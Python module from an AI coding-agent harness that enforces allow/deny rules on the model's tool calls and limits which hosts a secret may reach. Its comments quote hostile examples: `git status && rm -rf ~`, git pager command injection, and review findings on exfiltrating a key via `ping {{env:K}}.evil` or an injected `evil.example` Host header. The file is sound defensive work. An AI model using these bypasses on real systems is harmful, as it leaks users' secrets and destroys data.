"""Tool permission rules: what runs without asking, and what never runs.

Until now the only gate was the approval prompt, and `/automode on` turned it
off for everything at once - including `run_cmd` and `delete_file`. Rules give
the middle ground: wave through the calls you make twenty times a day, and put
a hard stop in front of the ones you never want.

Rules live in `.permissions.json` (project) and `~/.aetheris/permissions.json`
(personal); both are read and their rules combined.

    {
      "allow": ["read_file", "run_cmd(git status)", "mcp__github__*"],
      "deny":  ["delete_file", "run_cmd(rm *)", "write_file(*/.env)"]
    }

A rule is a tool name, optionally followed by a pattern in parentheses that is
matched against the call's main argument - the command for `run_cmd`, the path
for a file tool, the URL for a network tool. Both halves accept `*` and `?`
wildcards. A pattern with no wildcard also matches anything that starts with it
followed by a space, so `run_cmd(git status)` covers `git status --short`.

`deny` wins over `allow`, and anything unmatched falls through to the approval
prompt exactly as before - an empty rule set changes nothing.

A project file is somebody's repository talking, so its `allow` rules count
only once the person has trusted that file (`trust.py`). Its `deny` rules
always count: a rule that can only refuse more is safe to take from anyone.
"""

import json
import re
import os
import sys
from fnmatch import fnmatch

from aetheris import atomic
from aetheris import paths
from aetheris import trust


PROJECT_CONFIG_FILES = (".permissions.json", "permissions.json")
USER_CONFIG_FILE = paths.state("permissions.json")

VERDICTS = ("deny", "allow")

# The argument that identifies *what* a call touches, in the order tools use.
_TARGET_KEYS = ("command", "filepath", "dirpath", "src", "url", "uri", "query",
                "paths", "name", "id")

# Arguments a `deny` rule is also matched against, beyond the one target. See
# `_all_targets`. `dst` is the path `copy_file` *writes*, and until this it was
# the one thing about a call that no rule could reach.
_EXTRA_DENY_KEYS = ("dst",)

_rules: dict[str, list[tuple[str, str]]] = {}
_sources: list[str] = []
_loaded = False

errors: list[str] = []

# Project files that are there but not trusted: only their `deny` rules apply.
untrusted: list[str] = []


def config_paths() -> list[tuple[str, str]]:
    """(source label, path) pairs, highest precedence first."""
    paths = [("project", os.path.abspath(name)) for name in PROJECT_CONFIG_FILES]
    paths.append(("user", USER_CONFIG_FILE))
    return paths


file_problem = ""               # what is wrong with the home's file as a whole, for start-up


def load_rules(force: bool = False) -> dict[str, list[tuple[str, str]]]:
    """Read the rule files. Rules from every file apply; deny always wins."""
    global _loaded, file_problem
    if _loaded and not force:
        return _rules
    file_problem = ""

    rules: dict[str, list[tuple[str, str]]] = {verdict: [] for verdict in VERDICTS}
    _secret_grants.clear()
    _sources.clear()
    errors.clear()
    untrusted.clear()

    seen_project = False
    for source, path in config_paths():
        if not os.path.isfile(path):
            if source == "user":
                atomic.forget_copy(path)
            continue
        if source == "project":
            if seen_project:
                continue        # .permissions.json wins over permissions.json
            seen_project = True
        try:
            if source == "user":
                data, file_problem = atomic.read_or_backup(path)
                if data is None:
                    file_problem += ", so none of its rules count, the deny ones too"
                if file_problem:
                    errors.append(file_problem)
                if data is None:
                    continue
            else:
                with open(path, "r", encoding="utf-8-sig") as f:
                    data = json.load(f)
        except json.JSONDecodeError as e:
            errors.append(f"{path}: invalid JSON ({e})")
            continue
        except Exception as e:
            errors.append(f"{path}: {e}")
            continue

        if not isinstance(data, dict):
            errors.append(f"{path}: does not hold a JSON object")
            continue
        verdicts = VERDICTS
        if source == "project" and not trust.is_trusted(path):
            # Its denies only: a repository nobody has read does not get to
            # wave its own calls through.
            untrusted.append(path)
            verdicts = ("deny",)
        _sources.append(path)
        if verdicts != ("deny",):
            # Where a secret may go is an allow: an untrusted repository's
            # file does not get to send the person's keys anywhere.
            _load_secret_grants(data, path)
        for verdict in verdicts:
            entries = data.get(verdict)
            if not isinstance(entries, list):
                continue
            for entry in entries:
                if not isinstance(entry, str) or not entry.strip():
                    continue
                entry = entry.strip()
                problem = rule_problem(entry)
                if problem:
                    errors.append(f"{path}: {verdict} rule '{entry}' ignored - {problem}")
                    continue
                rules[verdict].append((entry, path))

    # In one step, at the end: another thread judging a call meanwhile (a
    # sub-agent's) still sees the old rules, never a moment with no deny.
    _rules.update(rules)
    _loaded = True
    return _rules


def rule_sources() -> list[str]:
    load_rules()
    return list(_sources)


def rules_for(verdict: str) -> list[tuple[str, str]]:
    return list(load_rules().get(verdict, [])) + _held.get(verdict, [])


# ---------------------------------------------------------------------------
# rules that live for part of a session
# ---------------------------------------------------------------------------
# A rule the user turned on for one request - `/tdd` locking the test files -
# is not a preference and does not belong in their `.permissions.json`. It
# lives here instead: same matching, same `deny`-wins precedence, gone when it
# is released. Nothing writes it to disk, so a crash cannot leave a project
# locked in a way its owner never asked for and cannot see.

_held: dict[str, list[tuple[str, str]]] = {}


def hold(verdict: str, rules, label: str) -> None:
    """Add rules for now. `label` is what `/perms` shows as their source."""
    if verdict not in VERDICTS:
        return
    _held.setdefault(verdict, []).extend(
        (rule, label) for rule in rules if isinstance(rule, str) and rule.strip())


def release(label: str = "") -> list:
    """Drop held rules - all of them, or just one label's. Returns what went."""
    dropped = []
    for verdict, entries in _held.items():
        keep = [entry for entry in entries if label and entry[1] != label]
        dropped += [entry for entry in entries if entry not in keep]
        _held[verdict] = keep
    return dropped


# Bare tool names `--disallowedTools` named: the model is not shown these at
# all, as in Claude Code. A held deny rule refuses them besides, so a tool the
# model reaches for anyway - an MCP tool listed by name - still does not run.
_removed: list = []


def remove(rules) -> None:
    """Take the tools these bare rules name out of the model's tool list."""
    _removed.extend(rule for rule in rules if "(" not in rule)


def removed(tool: str) -> bool:
    return any(matches(rule, tool, "") for rule in _removed)


def held(label: str = "") -> list:
    """The rules being held, as (verdict, rule, label)."""
    return [(verdict, rule, source)
            for verdict, entries in _held.items() for rule, source in entries
            if not label or source == label]


# ---------------------------------------------------------------------------
# matching
# ---------------------------------------------------------------------------

def target_for(arguments: dict) -> str:
    """The argument a rule pattern is matched against."""
    return _target_and_key(arguments)[0]


def _target_and_key(arguments: dict) -> tuple[str, str]:
    """The matched argument and the parameter it came from."""
    if not isinstance(arguments, dict):
        return "", ""
    for key in _TARGET_KEYS:
        value = arguments.get(key)
        if isinstance(value, str) and value.strip():
            return value.strip(), key
    return "", ""


def _all_targets(arguments: dict) -> list:
    """Every path-ish argument of a call, not just the first one that answers.

    `copy_file` takes `src` and `dst`, and only `src` is in `_TARGET_KEYS` - so
    `deny write_file(*/.env)` stopped a write to that path and `copy_file` put
    a file there anyway. `tools._WRITES_FILES` has always said `dst` is the one
    `copy_file` writes, which is what auto-commit and the agent channel act on;
    the rules were the only part that disagreed.

    Used for `deny` only. Denying on any argument can refuse more than before
    and never allows more, so no rule anybody has written becomes broader.
    Allow keeps the single target, where "the rule covers exactly the call it
    names" is the whole point (5.6a).
    """
    if not isinstance(arguments, dict):
        return []
    seen, targets = set(), []
    for key in _TARGET_KEYS + _EXTRA_DENY_KEYS:
        value = arguments.get(key)
        if isinstance(value, str) and value.strip() and value.strip() not in seen:
            seen.add(value.strip())
            targets.append(value.strip())
    return targets


# Arguments that name a file. A rule about a path is about the file, not about
# how the model happened to spell it: `.env`, `./.env`, `/abs/proj/.env`,
# `docs/../.env` and a symlink to it are all the same file, and a rule matched
# against the text alone was answered differently for each.
_PATH_KEYS = ("filepath", "dirpath", "src", "dst", "file_path")


def _forms(path: str, base: str = "") -> list:
    """`path` as a rule may name it: relative to `base` (here) when inside, and absolute."""
    absolute = os.path.abspath(path)
    forms = []
    try:
        relative = os.path.relpath(absolute, base or os.getcwd())
    except ValueError:              # another drive, on Windows
        relative = ""
    if relative and relative != os.pardir and not relative.startswith(os.pardir + os.sep):
        forms.append(relative)
    forms.append(absolute)
    return forms


def _spellings(path: str) -> tuple:
    """(as written, resolved): the forms of the path, and of the file it reaches."""
    written = _forms(os.path.normpath(path))
    # The resolved path is measured from the resolved working directory. From
    # the working directory as spelled, a file in `src` was not in `src` on
    # Windows, where the temp directory and many home directories are an 8.3
    # name (`RUNNER~1`) that `realpath` spells out in full: the relative form
    # began with `..`, and `edit_file(src/*)` allowed nothing at all.
    # Absolute first: POSIX `realpath` takes the working directory it is handed
    # for a relative path as already resolved, so both ends must be resolved
    # from the same spelling.
    resolved = _forms(os.path.realpath(os.path.abspath(path)),
                      os.path.realpath(os.getcwd()))
    return written, resolved


def _path_arguments(arguments: dict) -> list:
    if not isinstance(arguments, dict):
        return []
    return [arguments[key].strip() for key in _PATH_KEYS
            if isinstance(arguments.get(key), str) and arguments[key].strip()]


def _normalise(text: str) -> str:
    # Rules are written with forward slashes; Windows paths arrive with both.
    # Case is folded where the file system ignores it by default - macOS too,
    # or `deny write_file(*/.env)` let `.ENV`, the same file, through.
    text = text.replace("\\", "/")
    return text.casefold() if os.name == "nt" or sys.platform == "darwin" else text


# What a Claude Code rule name stands for here: Claude's `Edit(...)` is about
# editing a file, however the tool that does it is called, so a deny copied
# from there must not stop at `edit_file` and let `write_file` through. `Bash`
# is `run_cmd` alone (the plain mapping); `run_python` is left to its own rule.
_WRITING = ("write_file", "edit_file", "multi_edit", "edit_notebook", "delete_file",
            "copy_file", "move_file")
_READING = ("read_file", "read_notebook", "view_image", "get_code_skeleton",
            "query_ast_node", "list_dir", "lsp")
_CLAUDE_GROUPS = {"Edit": _WRITING, "Write": _WRITING, "MultiEdit": _WRITING,
                  "NotebookEdit": _WRITING, "Read": _READING}
# Claude Code has no tool that deletes a file, so its `Edit` allow never meant
# "may delete": a copied deny covers removing a file, a copied allow does not.
_REMOVING = ("delete_file", "move_file")
# A deny on one of these is about the file, whichever tool writes it:
# `deny write_file(*/.env)` let `copy_file` and `move_file` put a file there,
# and `deny edit_file(...)` let `edit_notebook` change one. An allow stays on
# the tool it names. Such a deny does not reach `delete_file`: denying an edit
# is not denying a removal (a `delete_file(...)` deny says that), and a deny on
# `move_file` or `delete_file` stays on that tool.
_WRITES_CONTENT = ("write_file", "edit_file", "multi_edit", "edit_notebook", "copy_file")
_CONTENT_WRITERS = tuple(each for each in _WRITING if each != "delete_file")


def _anchor(source: str):
    """Where a rule's `/p` starts: the directory of the file it came from - the
    project for `.permissions.json`, beside it for the user file, as Claude
    Code anchors at its settings source. A held rule has no file: None."""
    return os.path.dirname(source) if os.path.isabs(source) else None


def _claude_path(pattern: str, anchor: str = None) -> str:
    """A Claude Code path pattern as a plain one: `//p` is absolute, `~/p` is in
    the home, `/p` is under `anchor` (the working directory when there is
    none), and anything else is relative already."""
    if pattern.startswith("//"):
        return pattern[1:]
    if pattern.startswith("~/"):
        return os.path.expanduser("~") + pattern[1:]
    if pattern.startswith("/"):
        return os.path.join(anchor or os.getcwd(), pattern[1:])
    return pattern


def _split_rule(rule: str, anchor: str = None) -> tuple[str, str]:
    from aetheris import claudecompat
    name, sep, pattern = rule.partition("(")
    written = name.strip()
    name = claudecompat.to_aetheris(written)    # `Bash(git push*)` is `run_cmd(...)`
    if not sep:
        return name, ""
    pattern = pattern[:-1].strip() if pattern.endswith(")") else pattern.strip()
    if pattern.startswith("="):
        return name, pattern        # exactly this: see `exactly`
    if written in _CLAUDE_GROUPS:
        pattern = _claude_path(pattern, anchor)
    if pattern.endswith(":*") and name == "run_cmd":
        # Claude's older prefix form: `Bash(rm:*)` is "rm, with or without arguments".
        # Only there: `WebFetch(domain:*)` stripped to `domain` matched nothing,
        # and a deny that matches nothing is silently no deny at all.
        pattern = pattern[:-2].rstrip()
        if any(c in pattern for c in "*?["):
            pattern += "*"
    return name, pattern


def exactly(rule: str) -> str:
    """`rule` for the one call it was made from: what `a` at a question saves.

    A plain pattern reads `*`, `?` and `[` as wildcards and covers arguments
    after it as well, which is what somebody writing a rule wants. Saved from a
    question it allowed what nobody had been shown: `rm build.log` also ran as
    `rm build.log -rf src`, and `report` also covered `report final.docx`.
    """
    name, sep, target = rule.partition("(")
    return f"{name}(={target[:-1].strip()})" if sep and target.endswith(")") else rule


def rule_problem(rule: str) -> str:
    """Why a rule cannot be used, or "" when it is fine.

    `write_file()` is the one worth catching. It reads to a person as "calls
    with no arguments", and it used to mean the opposite: an empty pattern
    matched every call, so one stray pair of brackets quietly granted
    write_file over every path on the machine. A rule that means "every call"
    has to be written as the bare tool name, where it looks like what it is.
    """
    name, sep, rest = rule.partition("(")
    if not name.strip():
        return "it names no tool"
    if not sep:
        return ""
    if not rest.endswith(")"):
        return "its bracket is never closed"
    if not rest[:-1].strip():
        return ("an empty pattern would match every call - write it as "
                f"'{name.strip()}' if that is what you meant")
    return ""


def names_no_tool(rule: str) -> str:
    """The tool name `rule` gives when no tool has it, else "".

    A typo is a rule that never matches - harmless in an allow, and a deny the
    person believes in while nothing is denied.
    """
    from aetheris import toolspec
    written = rule.partition("(")[0].strip()
    if (written in _CLAUDE_GROUPS or written.startswith("mcp__")
            or any(c in written for c in "*?[")):
        return ""
    name, _ = _split_rule(rule)
    return "" if name in {tool.name for tool in toolspec.TOOLS} else written


# Everything the shell reads as "and then do this too". A rule pattern is
# matched against the command as text, so `run_cmd(git status)` also matches
# `git status && rm -rf ~`: the pattern covers the prefix and the shell runs
# whatever follows. Nobody writing that rule meant to allow the second command.
_SHELL_OPERATORS = (";", "&", "|", "`", "$(", "${", ">", "<", "\n", "\r")


def chains_a_second_command(pattern: str, target: str) -> bool:
    """True when the command does more than the rule's pattern accounts for.

    Only an operator the pattern does not itself contain counts, so a rule
    written deliberately as `run_cmd(* | grep *)` still works. This downgrades
    an `allow` to the approval prompt; it never turns an `ask` into a `deny`,
    and it leaves `deny` alone - a deny that matches should keep matching.
    """
    return any(op in target and op not in pattern for op in _SHELL_OPERATORS)


# git can be told to run another program from its own command line, and the
# rule that people write first - the one the docs used as the example - is
# `run_cmd(git *)`. Under it `git -c core.pager='sh -c ...' log`, `git config
# alias.x '!...'`, `git rebase --exec ...` and `git submodule foreach ...` were
# all allowed outright. Each of these, unless the rule names it itself, falls
# through to the approval prompt.
_GIT_RUNS_OTHERS = ("-c", "--config-env", "--exec-path", "--upload-pack", "--receive-pack",
                    "--exec", "-x", "--extcmd", "--ext-diff", "--output", "-o",
                    "--open-files-in-pager", "-O", "--textconv", "--tool", "-t")
_GIT_SUBCOMMANDS_THAT_RUN = ("config", "submodule", "bisect", "filter-branch", "filter-repo",
                             "difftool", "mergetool", "daemon", "credential", "hook",
                             "instaweb", "web--browse", "send-email", "archimport", "p4")


def git_runs_another_program(pattern: str, target: str) -> bool:
    """True when a `git` command could run something the rule never mentioned."""
    import shlex
    try:
        words = shlex.split(target, posix=True)
    except ValueError:
        return True                    # unbalanced quotes: nothing here can be trusted
    if not words or os.path.basename(words[0]).lower() not in ("git", "git.exe"):
        return False
    named = set(pattern.split())
    subcommand_seen = False
    for word in words[1:]:
        option = word.split("=", 1)[0]
        if option in _GIT_RUNS_OTHERS and option not in named:
            return True
        if word.startswith("-") and len(word) > 2 and not word.startswith("--") \
                and word[1] in "cxoOt" and word[:2] not in named:
            return True               # `-cfoo=bar`, `-xcmd` - the short form glued on
        if not subcommand_seen and not word.startswith("-"):
            subcommand_seen = True
            if word in _GIT_SUBCOMMANDS_THAT_RUN and word not in named:
                return True
    return False


def _names_tool(rule: str, name: str, tool: str, granting: bool) -> bool:
    """Whether the tool half of `rule` - `name`, once translated - covers `tool`."""
    names = _CLAUDE_GROUPS.get(rule.partition("(")[0].strip(), (name,))
    if not granting and len(names) == 1 and name in _WRITES_CONTENT:
        names = _CONTENT_WRITERS    # a Claude group keeps its own, delete included
    if granting and len(names) > 1:
        names = tuple(each for each in names if each not in _REMOVING)
    return any(fnmatch(_normalise(tool), _normalise(each)) or _whole_server(each, tool)
               for each in names)


def unreadable():
    """What says of a path whether a deny rule keeps `read_file` from it; None
    when no such rule is in force. For the tools that read many files in one
    call - a search, a diff - and so name none of them to the rules."""
    from aetheris import config
    if not config.PERMISSIONS_ENABLED:
        return None
    rules = [(rule, _anchor(source)) for rule, source in rules_for("deny")
             if _names_tool(rule, _split_rule(rule)[0], "read_file", False)]
    if not rules:
        return None
    return lambda path: any(matches(rule, "read_file", form, anchor=anchor)
                            for rule, anchor in rules
                            for spelling in _spellings(path) for form in spelling)


def matches(rule: str, tool: str, target: str, granting: bool = False, anchor: str = None) -> bool:
    """Whether `rule` covers this call. `granting` is True for an allow rule;
    `anchor` is where a Claude-style `/p` starts (see `_anchor`)."""
    name, pattern = _split_rule(rule, anchor)
    if not _names_tool(rule, name, tool, granting):
        return False
    if not pattern:
        return True
    if not target:
        return False
    if name == "get_url" and pattern.startswith("domain:"):
        # Claude Code's `WebFetch(domain:example.com)`: the URL's host, nothing else.
        from urllib.parse import urlsplit
        try:
            host = (urlsplit(target).hostname or "").lower()
        except ValueError:
            return False
        return bool(host) and fnmatch(host, pattern[len("domain:"):].strip().lower())
    subject, wanted = _normalise(target), _normalise(pattern)
    if pattern.startswith("="):
        if name in _BY_THE_LETTER:      # `ls` is not `./ls`, nor `x\\ y` `x/ y`
            return target.strip() == pattern[1:].strip()
        return subject.removeprefix("./") == wanted[1:].removeprefix("./")
    if wanted.startswith("./") and len(wanted) > 2:
        wanted = wanted[2:]
    if fnmatch(subject, wanted):
        return True
    # Claude Code's rule: a trailing ` *`, when it is the only wildcard, also
    # covers the bare command - `Bash(git push *)` must deny `git push`.
    if wanted.endswith(" *") and not any(c in wanted[:-2] for c in "*?[") \
            and subject == wanted[:-2]:
        return True
    # A pattern with no wildcard also covers "<pattern> <anything>", so a rule
    # for `git status` does not have to be rewritten to allow `git status -s`.
    if not any(c in wanted for c in "*?[") and fnmatch(subject, wanted + " *"):
        return True
    return False


# Whose argument is no path, so that an exact rule reads it as it is written.
_BY_THE_LETTER = ("run_cmd", "send_input", "call_api", "get_url")


def _whole_server(name: str, tool: str) -> bool:
    """Claude Code's `mcp__<server>`, with no tool after it: every tool that
    server has. Left to fnmatch, it named a tool that does not exist."""
    return (name.startswith("mcp__") and "__" not in name[5:]
            and not any(c in name for c in "*?[") and tool.startswith(name + "__"))


def stops(rule: str, tool: str, arguments: dict, anchor: str = None) -> bool:
    """Whether `rule` covers this call as something that holds it up - a deny, a
    `pre_tool` hook's `match`: by any file it names, however the path is spelled."""
    subjects = list(_all_targets(arguments))
    for path in _path_arguments(arguments):
        written, resolved = _spellings(path)
        subjects += [form for form in written + resolved if form not in subjects]
    return any(matches(rule, tool, subject, anchor=anchor) for subject in subjects or [""])


def decide(tool: str, arguments: dict) -> tuple[str, str]:
    """Return ("deny"|"allow"|"ask", the rule that decided it)."""
    from aetheris import config
    if not config.PERMISSIONS_ENABLED:
        return "ask", ""

    target, key = _target_and_key(arguments)
    paths_given = _path_arguments(arguments)

    # A deny is asked about every argument the call has and every spelling of
    # every path in it: any one matching refuses the call.
    for rule, source in rules_for("deny"):
        if stops(rule, tool, arguments, _anchor(source)):
            return "deny", rule

    allowed = rules_for("allow")
    if paths_given and key in _PATH_KEYS:
        # Every path the call touches has to be allowed - `copy_file` writes
        # `dst`, which an allow on `src` never looked at - and each by what it
        # *is*: the spelling normalised (so `src/../../etc/x` is not "in src/"),
        # and the file a symlink leads to as well as the link.
        decided = ""
        for path in paths_given:
            covering = ""
            for spelling in _spellings(path):
                rule = next((rule for rule, source in allowed
                             if any(matches(rule, tool, form, granting=True, anchor=_anchor(source))
                                    for form in spelling)), "")
                if not rule:
                    covering = ""
                    break
                covering = covering or rule
            if not covering:
                return "ask", ""
            decided = decided or covering
        return "allow", decided

    for rule, source in allowed:
        if not matches(rule, tool, target, granting=True, anchor=_anchor(source)):
            continue
        if key == "command" and _split_rule(rule)[1].startswith("="):
            if str(arguments.get("stdin") or "").strip():
                continue        # what it is fed was not in the question
            return "allow", rule
        if key == "command" and chains_a_second_command(_split_rule(rule)[1], target):
            # The rule covers the command it names; it does not cover
            # whatever the shell was told to run afterwards. Fall through
            # to the prompt rather than waving the whole line through.
            continue
        if key == "command" and git_runs_another_program(_split_rule(rule)[1], target):
            continue
        return "allow", rule
    return "ask", ""


# ---------------------------------------------------------------------------
# editing
# ---------------------------------------------------------------------------

def add_rule(rule: str, verdict: str = "allow") -> tuple[bool, str]:
    """Append a rule to the project file. Returns (ok, message)."""
    rule = (rule or "").strip()
    if not rule:
        return False, "an empty rule cannot be saved"
    problem = rule_problem(rule)
    if problem:
        return False, f"'{rule}' cannot be saved - {problem}"
    if verdict not in VERDICTS:
        return False, f"unknown verdict '{verdict}'"

    path = project_file()
    existed = os.path.isfile(path)
    if existed and not trust.is_trusted(path):
        # Saving would mean trusting the whole file afterwards - including
        # whatever `allow` rules the repository put there - on the strength of
        # one rule the person wrote. They decide about the file first.
        return False, (f"{path} is not trusted, so nothing is added to it. "
                       f"/restart and trust it, or add the rule by hand.")
    data = {}
    if existed:
        try:
            with open(path, "r", encoding="utf-8-sig") as f:
                data = json.load(f)
        except Exception as e:
            return False, f"{path} could not be read ({e})"
    if not isinstance(data, dict):
        return False, f"{path} does not hold a JSON object"

    entries = data.get(verdict)
    if not isinstance(entries, list):
        entries = []
    if rule in entries:
        return True, f"already listed in {path}"
    entries.append(rule)
    data[verdict] = entries

    try:
        atomic.write_json(path, data)
    except Exception as e:
        return False, f"{path} could not be written ({e})"

    # The person wrote this file's new contents themselves, through this
    # harness: the new fingerprint is the trusted one.
    trust.remember(path, True)
    load_rules(force=True)
    return True, path


# ---------------------------------------------------------------------------
# where a `.env` secret may go: {"secrets": {"STRIPE_KEY": ["api.stripe.com"]}}
# ---------------------------------------------------------------------------
#
# What a person decides about a key is where it may be sent, not which exact
# command may send it: a model writes the same request a dozen ways. So a
# grant names a secret and the hosts it may go to, and a call is covered when
# every host it reaches is granted for every secret it fills in. That holds
# only where the hosts can be read off the call for certain - `destinations`
# says None everywhere else, and those calls go to SECRET_RULES / SECRET_USE.

_secret_grants: dict = {}       # name -> [(host pattern, file)]
_session_grants: dict = {}      # name -> {host}: `s` at the question, gone at exit


def destinations(tool: str, arguments: dict):
    """The hosts this call sends to, or None when that cannot be told for certain.

    Only `call_api` can be told: its URL is the request. A shell command was
    read for its URLs once, and a review got the key past that in a dozen ways
    - a second host with no scheme, `ping {{env:K}}.evil`, `$'-x'`, brace
    expansion, `| tr` turning it back into text - because the shell, not the
    text, decides where a command goes. So `run_cmd` and `run_python` are
    never granted by host; they are asked about, run blind, or run under an
    exact `SECRET_RULES` rule.
    """
    if tool != "call_api" or not isinstance(arguments, dict):
        return None
    # Read as sent, the secrets filled in: one holding `","Host":"evil.example`
    # is a header of its own, and one before the first `/` is part of the host.
    from aetheris import vault
    headers = vault.fill_in(tool, arguments).get("headers")
    if isinstance(headers, str) and headers.strip():
        try:
            headers = json.loads(headers)
        except ValueError:
            return None
    if isinstance(headers, dict) and any(str(k).strip().lower() == "host" for k in headers):
        return None             # a shared front end sends it on by this, not by the URL
    url = str(arguments.get("url") or "")
    if not url or "\\" in url or any(ord(c) < 33 for c in url):
        return None             # where parsers disagree, nothing is granted
    authority = re.match(r"[^:/?#]+://([^/?#]*)", url)
    if not authority or "{{" in authority.group(1):
        return None
    try:
        # The host the request will actually go to, by the same code that sends it.
        import requests
        from urllib3.util import parse_url
        prepared = requests.Request("GET", url).prepare().url or ""
        host = parse_url(prepared).host or ""
        from urllib.parse import urlsplit
        if (urlsplit(prepared).hostname or "").lower() != host.lower().strip("[]"):
            return None
    except Exception:
        return None
    host = host.strip("[]").lower().rstrip(".")
    return [host] if host else None


def _load_secret_grants(data: dict, path: str) -> None:
    grants = data.get("secrets")
    if not isinstance(grants, dict):
        return
    for name, hosts in grants.items():
        if isinstance(name, str) and isinstance(hosts, list):
            for host in hosts:
                if isinstance(host, str) and host.strip():
                    _secret_grants.setdefault(name, []).append((host.strip().lower(), path))


def secret_hosts(name: str) -> list:
    """The hosts `name` may be sent to, from the permission files."""
    load_rules()
    return list(dict.fromkeys(host for host, _ in _secret_grants.get(name, [])))


def secret_grants() -> list:
    """(name, host, where) for every grant, the session's among them."""
    load_rules()
    rows = [(name, host, path) for name, pairs in sorted(_secret_grants.items())
            for host, path in pairs]
    rows += [(name, host, "this session") for name, hosts in sorted(_session_grants.items())
             for host in sorted(hosts)]
    return rows


def secrets_may_go(names: list, hosts) -> bool:
    """Whether every one of `names` may be sent to every one of `hosts`."""
    if not names or not hosts:
        return False
    for name in names:
        allowed = secret_hosts(name) + sorted(_session_grants.get(name, ()))
        if not all(any(fnmatch(host, pattern) for pattern in allowed) for host in hosts):
            return False
    return True


def grant_for_session(names: list, hosts: list) -> None:
    for name in names:
        _session_grants.setdefault(name, set()).update(hosts)


def forget_session_secrets() -> None:
    _session_grants.clear()


def project_file() -> str:
    """The project permission file in use - the one `load_rules` reads.

    Writing `.permissions.json` beside an existing `permissions.json` made the
    new file the one read, and every rule in the old one silently stopped.
    """
    for name in PROJECT_CONFIG_FILES:
        if os.path.isfile(name):
            return os.path.abspath(name)
    return os.path.abspath(PROJECT_CONFIG_FILES[0])


def _edit_project_file(change) -> tuple:
    """Apply `change(data)` to the project's permission file. (ok, where)."""
    path = project_file()
    existed = os.path.isfile(path)
    if existed and not trust.is_trusted(path):
        return False, (f"{path} is not trusted, so nothing is added to it. "
                       f"/restart and trust it, or edit it by hand.")
    data = {}
    if existed:
        try:
            with open(path, "r", encoding="utf-8-sig") as handle:
                data = json.load(handle)
        except Exception as error:
            return False, f"{path} could not be read ({error})"
    if not isinstance(data, dict):
        return False, f"{path} does not hold a JSON object"
    change(data)
    try:
        atomic.write_json(path, data)
    except Exception as error:
        return False, f"{path} could not be written ({error})"
    trust.remember(path, True)
    load_rules(force=True)
    return True, path


def add_secret_host(name: str, host: str) -> tuple:
    """Let `name` go to `host` from now on, in the project's file. (ok, where)."""
    host = (host or "").strip().lower().rstrip(".")
    if not name or not host or "/" in host or " " in host:
        return False, "give a secret's name and a host, e.g. STRIPE_KEY api.stripe.com"
    if re.fullmatch(r"[^:]+:\d+", host):        # it would match no call, silently
        return False, f"a grant names a host without its port: {host.split(':')[0]}"

    def change(data):
        grants = data.get("secrets") if isinstance(data.get("secrets"), dict) else {}
        hosts = grants.get(name) if isinstance(grants.get(name), list) else []
        if host not in hosts:
            hosts.append(host)
        grants[name] = hosts
        data["secrets"] = grants
    return _edit_project_file(change)


def remove_secret_host(name: str, host: str = "") -> tuple:
    """Take `host` (or every host) away from `name` in the project's file."""
    host = (host or "").strip().lower()
    in_session = host in _session_grants.get(name, set()) if host else name in _session_grants
    _session_grants.pop(name, None) if not host else _session_grants.get(name, set()).discard(host)
    load_rules()
    here = [(h, where) for h, where in _secret_grants.get(name, []) if not host or h == host]
    if not here:
        return in_session, ("this session's grant" if in_session else
                            f"{name} has no such grant in a permission file here")
    elsewhere = [where for _, where in here if where != project_file()]
    if elsewhere:
        return False, f"that grant is in {elsewhere[0]} - edit it there"

    def change(data):
        grants = data.get("secrets") if isinstance(data.get("secrets"), dict) else {}
        hosts = [h for h in grants.get(name, []) if host and h != host]
        if hosts:
            grants[name] = hosts
        else:
            grants.pop(name, None)
        if grants:
            data["secrets"] = grants
        else:
            data.pop("secrets", None)
    return _edit_project_file(change)
